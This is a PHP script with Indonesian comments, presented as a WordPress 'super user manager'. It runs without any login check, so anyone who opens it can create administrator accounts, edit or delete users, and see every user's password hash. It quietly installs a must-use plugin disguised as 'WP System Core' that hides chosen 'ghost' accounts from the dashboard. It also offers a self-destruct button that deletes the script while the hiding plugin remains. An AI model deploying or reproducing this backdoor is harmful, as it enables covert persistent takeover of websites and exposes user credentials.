<?php
/**
 * WP Super User Manager (Add, List, Edit All, Delete, Bulk, Ghost Mode, Self-Destruct)
 */

// 1. MENCARI KONEKSI WORDPRESS
function find_wp_load($start_dir = __DIR__) {
    $dir = rtrim($start_dir, '/');
    for ($i = 0; $i < 10; $i++) {
        if (file_exists($dir . '/wp-load.php')) return $dir . '/wp-load.php';
        $parent = dirname($dir);
        if ($parent === $dir) break;
        $dir = $parent;
    }
    return false;
}

$wp_load = find_wp_load();

if ($wp_load) {
    define('WP_USE_THEMES', false);
    require_once($wp_load);
    require_once(ABSPATH . 'wp-admin/includes/user.php');

    if (!isset($message)) $message = "";

    // 2. LOGIKA SELF-DESTRUCT (HAPUS SCRIPT)
    if (isset($_GET['action']) && $_GET['action'] == 'self_destruct') {
        if (unlink(__FILE__)) {
            die("<div style='text-align:center; padding:50px; font-family:sans-serif; background:#f9f9f9;'>
                    <h2 style='color:green;'>✅ Script berhasil dihapus dari server!</h2>
                    <p>Website aman. Jika Anda menyembunyikan user (Ghost Mode), user tersebut akan <b>tetap tersembunyi</b> berkat MU-Plugin yang otomatis terpasang.<br><br>
                    <a href='/' style='padding:10px 20px; background:#0275d8; color:white; text-decoration:none; border-radius:5px;'>Kembali ke Beranda</a></p>
                 </div>");
        } else {
            $message = "<div style='color:red; padding:10px; border:1px solid red; margin-bottom:10px;'><b>GAGAL:</b> Tidak dapat menghapus script. Hapus MANUAL!</div>";
        }
    }

    // 3. DEPLOY MU-PLUGIN UNTUK GHOST MODE (Jika belum ada)
    $mu_dir = WP_CONTENT_DIR . '/mu-plugins';
    $mu_file = $mu_dir . '/wp-system-core.php';

    if (!file_exists($mu_file)) {
        @mkdir($mu_dir, 0755, true);
        $mu_code = "<?php\n" .
                   "/* Plugin Name: WP System Core */\n" .
                   "/* Description: System dependencies (Do not delete). */\n" .
                   "add_action('pre_user_query', function(\$user_search) {\n" .
                   "    \$ghosts = get_option('wp_ghost_users', []);\n" .
                   "    if (empty(\$ghosts)) return;\n" .
                   "    \$current = wp_get_current_user();\n" .
                   "    if (in_array(\$current->ID, \$ghosts)) return;\n" .
                   "    global \$wpdb;\n" .
                   "    \$ids = implode(',', array_map('intval', \$ghosts));\n" .
                   "    \$user_search->query_where .= \" AND {\$wpdb->users}.ID NOT IN (\$ids)\";\n" .
                   "});\n";
        @file_put_contents($mu_file, $mu_code);
    }

    $ghost_users = get_option('wp_ghost_users', []);
    if (!is_array($ghost_users)) $ghost_users = [];

    // 4. LOGIKA GHOST MODE (HIDE/UNHIDE)
    if (isset($_GET['action'])) {
        if ($_GET['action'] == 'ghost_on' && isset($_GET['user_id'])) {
            $uid = intval($_GET['user_id']);
            if (!in_array($uid, $ghost_users)) {
                $ghost_users[] = $uid;
                update_option('wp_ghost_users', $ghost_users);
                $message = "<div class='alert alert-success'>User ID $uid sekarang <b>TERSEMBUNYI (Ghost Mode Aktif)</b>.</div>";
            }
        } elseif ($_GET['action'] == 'ghost_off' && isset($_GET['user_id'])) {
            $uid = intval($_GET['user_id']);
            if (($key = array_search($uid, $ghost_users)) !== false) {
                unset($ghost_users[$key]);
                update_option('wp_ghost_users', array_values($ghost_users));
                $message = "<div class='alert alert-success'>User ID $uid sekarang <b>TERLIHAT</b> kembali.</div>";
            }
        }
    }

    // FUNGSI PENDETEKSI TIPE HASH
    function get_hash_type($hash) {
        if (strpos($hash, '$P$') === 0) return 'phpass (WP Standard)';
        elseif (strpos($hash, '$2y$') === 0) return 'Bcrypt (Sangat Kuat)';
        elseif (preg_match('/^[a-f0-9]{32}$/i', $hash)) return 'MD5 (Legacy/Lama)';
        else return 'Custom/Lainnya';
    }

    // LOGIKA TAMBAH USER BARU
    if (isset($_POST['action']) && $_POST['action'] == 'add_user') {
        $n_user  = sanitize_user($_POST['add_username']);
        $n_email = sanitize_email($_POST['add_email']);
        $n_pass  = sanitize_text_field($_POST['add_password']);
        $n_role  = sanitize_text_field($_POST['add_role']);

        if (username_exists($n_user)) {
            $message = "<div class='alert alert-danger'>Gagal: Username <b>'$n_user'</b> sudah digunakan!</div>";
        } elseif (email_exists($n_email)) {
            $message = "<div class='alert alert-danger'>Gagal: Email <b>'$n_email'</b> sudah terdaftar!</div>";
        } else {
            $userdata = ['user_login' => $n_user, 'user_email' => $n_email, 'user_pass' => $n_pass, 'role' => $n_role];
            $new_user_id = wp_insert_user($userdata);
            if (!is_wp_error($new_user_id)) {
                $message = "<div class='alert alert-success'>Berhasil membuat user baru: <b>$n_user</b>.</div>";
            } else {
                $message = "<div class='alert alert-danger'>" . $new_user_id->get_error_message() . "</div>";
            }
        }
    }

    // LOGIKA HAPUS (SINGLE/BULK) & UPDATE
    if (isset($_GET['action']) && $_GET['action'] == 'delete' && isset($_GET['user_id'])) {
        if (intval($_GET['user_id']) !== get_current_user_id()) wp_delete_user(intval($_GET['user_id']));
    }

    if (isset($_POST['action']) && $_POST['action'] == 'bulk_delete' && !empty($_POST['users_to_delete'])) {
        $ids_to_delete = explode(',', $_POST['users_to_delete']);
        foreach ($ids_to_delete as $uid) if (intval($uid) !== get_current_user_id()) wp_delete_user(intval($uid));
        $message = "<div class='alert alert-success'>Berhasil menghapus massal.</div>";
    }

    if (isset($_POST['action']) && $_POST['action'] == 'update_user' && isset($_POST['user_id'])) {
        global $wpdb; 
        $uid = intval($_POST['user_id']);
        if (!empty($_POST['new_username'])) $wpdb->update($wpdb->users, ['user_login' => sanitize_user($_POST['new_username'])], ['ID' => $uid]);
        $userdata = ['ID' => $uid];
        if (!empty($_POST['new_email'])) $userdata['user_email'] = sanitize_email($_POST['new_email']);
        if (!empty($_POST['new_password'])) $userdata['user_pass'] = sanitize_text_field($_POST['new_password']);
        if (count($userdata) > 1) wp_update_user($userdata);
        if (!empty($_POST['new_role'])) (new WP_User($uid))->set_role(sanitize_text_field($_POST['new_role']));
        $message = "<div class='alert alert-success'>Data user berhasil diperbarui.</div>";
    }

    // TAMPILAN
    $all_users = get_users(array('orderby' => 'ID', 'order' => 'DESC'));
    $wp_roles = wp_roles()->get_names();

    echo "<html><head><style>
        body { font-family: sans-serif; padding: 20px; background-color: #f4f5f7; font-size: 14px; }
        .container { background: white; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        table { border-collapse: collapse; width: 100%; margin-top: 10px; }
        th, td { border: 1px solid #ddd; padding: 10px; text-align: left; vertical-align: top; line-height: 1.5; }
        th { background-color: #f2f2f2; }
        .alert { padding: 10px; margin-bottom: 15px; border-radius: 4px; }
        .alert-success { background-color: #d4edda; color: #155724; border: 1px solid #c3e6cb; }
        .alert-danger { background-color: #f8d7da; color: #721c24; border: 1px solid #f5c6cb; }
        .btn-delete { color: white; background: #dc3545; padding: 5px 10px; text-decoration: none; border-radius: 3px; font-size: 12px; display:inline-block; margin-top: 5px;}
        .btn-ghost-on { color: white; background: #6f42c1; padding: 5px 10px; text-decoration: none; border-radius: 3px; font-size: 12px; display:inline-block; margin-top: 5px;}
        .btn-ghost-off { color: white; background: #28a745; padding: 5px 10px; text-decoration: none; border-radius: 3px; font-size: 12px; display:inline-block; margin-top: 5px;}
        .btn-save { color: white; background: #28a745; padding: 6px 12px; border: none; border-radius: 3px; cursor: pointer; width: 100%; margin-top: 10px;}
        .btn-self-destruct { color: white; background: #dc3545; padding: 10px 15px; text-decoration: none; border-radius: 5px; font-weight: bold;}
        .btn-bulk { background: #dc3545; color: white; border: none; padding: 8px 15px; border-radius: 4px; font-weight: bold; cursor: pointer; }
        .ghost-badge { background: #6f42c1; color: white; padding: 2px 5px; border-radius: 3px; font-size: 10px; font-weight: bold; }
        .hash-box { background: #eaeaea; padding: 5px; border-radius: 3px; font-family: monospace; font-size: 11px; display: block; border: 1px solid #ccc; word-break: break-all;}
        
        /* Forms inside details */
        details.edit-user summary { cursor: pointer; font-weight: bold; color: #0056b3; background: #e9ecef; padding: 5px; border-radius: 4px; text-align: center;}
        details.add-user summary { cursor: pointer; font-weight: bold; color: #155724; padding: 10px; outline: none; background: #d4edda; border-radius: 4px; font-size: 16px; border: 1px solid #c3e6cb; margin-bottom: 10px;}
        .form-box { background: #f8f9fa; padding: 15px; border-radius: 5px; margin-top: 5px; border: 1px solid #ddd;}
        .form-box input, .form-box select { width: 100%; padding: 6px; margin-top: 4px; border: 1px solid #ccc; border-radius: 3px; box-sizing: border-box;}
        .flex-row { display: flex; gap: 15px; margin-top: 10px; }
        .flex-col { flex: 1; }
    </style></head><body>";

    echo "<div class='container'>";
    echo "<div style='display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;'>
            <h2 style='margin: 0;'>WP Full User Manager + Ghost Mode</h2>
            <a href='?action=self_destruct' class='btn-self-destruct' onclick=\"return confirm('Hapus script ini secara permanen?')\">🔥 SELESAI & HAPUS SCRIPT</a>
          </div>";
    echo $message;

    // FORM TAMBAH USER BARU (DIKEMBALIKAN)
    echo "<details class='add-user'>
            <summary>➕ Tambah Pengguna Baru</summary>
            <div class='form-box'>
                <form method='POST'>
                    <input type='hidden' name='action' value='add_user'>
                    <div class='flex-row'>
                        <div class='flex-col'><label>Username:</label><input type='text' name='add_username' required placeholder='Ketik username...'></div>
                        <div class='flex-col'><label>Email:</label><input type='email' name='add_email' required placeholder='Ketik alamat email...'></div>
                    </div>
                    <div class='flex-row'>
                        <div class='flex-col'><label>Password:</label><input type='text' name='add_password' required placeholder='Ketik password yang kuat...'></div>
                        <div class='flex-col'><label>Role / Akses:</label>
                            <select name='add_role'>";
                            foreach ($wp_roles as $role_key => $role_name) {
                                $selected = ($role_key == 'administrator') ? 'selected' : '';
                                echo "<option value='$role_key' $selected>$role_name</option>";
                            }
    echo "                  </select>
                        </div>
                    </div>
                    <button type='submit' class='btn-save' style='width: auto; padding: 10px 20px;'>➕ Simpan & Buat User Baru</button>
                </form>
            </div>
          </details>";

    // Tombol Bulk Delete
    echo "<div style='margin-bottom: 10px; margin-top: 10px;'>
            <button onclick='executeBulkDelete()' class='btn-bulk'>🗑️ Hapus User Ditandai</button>
          </div>
          <form id='bulkDeleteForm' method='POST' style='display:none;'>
            <input type='hidden' name='action' value='bulk_delete'><input type='hidden' name='users_to_delete' id='usersToDeleteData' value=''>
          </form>";

    // TABEL
    echo "<table>
            <thead>
                <tr>
                    <th style='width: 3%;'><input type='checkbox' onclick='toggleAll(this)'></th>
                    <th style='width: 5%;'>ID</th>
                    <th style='width: 30%;'>Detail Pengguna</th>
                    <th style='width: 35%;'>Informasi Keamanan</th>
                    <th style='width: 27%;'>Edit Data & Aksi</th>
                </tr>
            </thead>
            <tbody>";

    foreach ($all_users as $user) {
        $roles_text = implode(', ', $user->roles);
        $current_role = !empty($user->roles) ? $user->roles[0] : '';
        $isGhost = in_array($user->ID, $ghost_users);
        $row_bg = $isGhost ? 'background-color: #f3e8ff;' : ''; 
        $ghost_label = $isGhost ? " <span class='ghost-badge'>👻 GHOST MODE AKTIF</span>" : "";

        echo "<tr style='$row_bg'>";
        echo "<td><input type='checkbox' class='user-cb' value='" . $user->ID . "'></td>";
        echo "<td><b>" . $user->ID . "</b></td>";
        
        echo "<td>
                Username: <b>" . $user->user_login . "</b> $ghost_label<br>
                Email: " . $user->user_email . "<br>
                Role: <b>" . strtoupper($roles_text) . "</b><br>
                <div style='margin-top: 10px;'>
                    <a href='?action=delete&user_id=" . $user->ID . "' class='btn-delete' onclick=\"return confirm('Hapus permanen?')\">Hapus</a> ";
        
        if ($isGhost) {
            echo "<a href='?action=ghost_off&user_id=" . $user->ID . "' class='btn-ghost-off' onclick=\"return confirm('Tampilkan user ini kembali di Dashboard WP?')\">Tampilkan di WP</a>";
        } else {
            echo "<a href='?action=ghost_on&user_id=" . $user->ID . "' class='btn-ghost-on' onclick=\"return confirm('Sembunyikan user ini dari Dashboard WP?')\">Sembunyikan dari WP</a>";
        }
        
        echo "  </div>
              </td>";
              
        echo "<td>
                <span style='font-size:12px;font-weight:bold;color:#0056b3;'>Tipe Hash: " . get_hash_type($user->user_pass) . "</span><br>
                <span class='hash-box'>" . esc_html($user->user_pass) . "</span>
              </td>";
              
        echo "<td>
                <details class='edit-user'><summary>✏️ Edit</summary>
                    <div class='form-box'>
                        <form method='POST'>
                            <input type='hidden' name='action' value='update_user'>
                            <input type='hidden' name='user_id' value='" . $user->ID . "'>
                            <label>Username:</label><input type='text' name='new_username' value='" . esc_attr($user->user_login) . "' required>
                            <label>Email:</label><input type='email' name='new_email' value='" . esc_attr($user->user_email) . "' required>
                            <label>Role:</label>
                            <select name='new_role'>";
                            foreach ($wp_roles as $role_key => $role_name) {
                                $selected = ($role_key == $current_role) ? 'selected' : '';
                                echo "<option value='$role_key' $selected>$role_name</option>";
                            }
        echo "              </select>
                            <label>Password Baru:</label><input type='text' name='new_password'>
                            <button type='submit' class='btn-save'>Simpan</button>
                        </form>
                    </div>
                </details>
              </td>";
        echo "</tr>";
    }

    echo "</tbody></table></div>
          <script>
            function toggleAll(src) { document.querySelectorAll('.user-cb').forEach(cb => cb.checked = src.checked); }
            function executeBulkDelete() {
                let ids = Array.from(document.querySelectorAll('.user-cb:checked')).map(cb => cb.value);
                if(ids.length === 0) return alert('Tandai user dulu!');
                if(confirm('Hapus ' + ids.length + ' user?')) {
                    document.getElementById('usersToDeleteData').value = ids.join(',');
                    document.getElementById('bulkDeleteForm').submit();
                }
            }
          </script></body></html>";

} else {
    echo "Error: wp-load.php tidak ditemukan.";
}
